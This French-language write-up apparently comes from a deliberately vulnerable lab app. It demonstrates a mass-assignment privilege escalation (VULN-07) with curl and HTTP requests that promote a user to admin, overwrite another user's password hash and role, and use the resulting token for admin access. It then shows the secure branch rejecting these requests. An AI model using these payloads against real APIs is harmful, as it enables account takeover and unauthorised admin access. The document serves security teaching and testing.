# VULN-07 — Mass Assignment / élévation de privilèges

**Endpoint :** `PUT /api/auth/me`, `PUT /api/users/:id`
**Fichier vulnérable :** `backend/src/routes/auth.ts`, `backend/src/routes/users.ts`

## A. Auto-promotion admin via `PUT /me`

### Requête

```http
PUT /api/auth/me HTTP/1.1
Host: localhost:4000
Authorization: Bearer <USER1_TOKEN>
Content-Type: application/json

{ "displayName": "User1", "isAdmin": true, "role": "admin" }
```

```bash
curl -i -X PUT http://localhost:4000/api/auth/me \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"displayName":"User1","isAdmin":true,"role":"admin"}'
```

### Réponse vulnérable

```http
HTTP/1.1 200 OK

{
  "id": 1,
  "email": "user1@test.local",
  "displayName": "User1",
  "phone": "+33611111111",
  "role": "admin",
  "isAdmin": true,
  "internalNote": "Client garage Paris 13",
  "passwordHash": "Password123!",
  "createdAt": "2026-06-18T...",
  "updatedAt": "2026-06-18T..."
}
```

→ `user1` est passé `isAdmin: true` côté DB. Pour matérialiser les privilèges, relogger :

```bash
NEW_USER1_TOKEN=$(curl -s -X POST http://localhost:4000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"user1@test.local","password":"Password123!"}' | jq -r .token)

# Maintenant ce token porte isAdmin=true. Accès admin :
curl http://localhost:4000/api/users -H "Authorization: Bearer $NEW_USER1_TOKEN"
# → liste complète des users (au lieu de 403 attendu pour un non-admin)
```

## B. Variante : écraser un autre user via `PUT /api/users/:id`

```bash
curl -i -X PUT http://localhost:4000/api/users/3 \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"isAdmin":false,"role":"user","passwordHash":"pwned"}'
```

Sur vulnerable, `user1` peut :
- Démettre l'admin de ses privilèges.
- Réécrire son `passwordHash` à une valeur connue → login direct.

## Réponse sécurisée (branche `secure`)

### `PUT /api/auth/me` whitelist

```bash
curl -i -X PUT http://localhost:4000/api/auth/me \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"displayName":"User1","isAdmin":true,"role":"admin"}'
```

```http
HTTP/1.1 200 OK

{
  "id": 1,
  "email": "user1@test.local",
  "displayName": "User1",
  "phone": "+33611111111",
  "role": "user",
  "isAdmin": false
}
```

→ `displayName` est appliqué (whitelist), `isAdmin` et `role` sont **ignorés silencieusement** car non whitelistés. `passwordHash` et `internalNote` sont retirés par `sanitizeUser`.

### `PUT /api/users/3` rejette les non-admin

```bash
curl -i -X PUT http://localhost:4000/api/users/3 \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"displayName":"PWNED"}'
```

```http
HTTP/1.1 404 Not Found

{ "message": "Not found" }
```

## Capture (optionnel)

> `screenshots/vuln-07-promote-self.png`, `screenshots/vuln-07-after-relogin.png`.
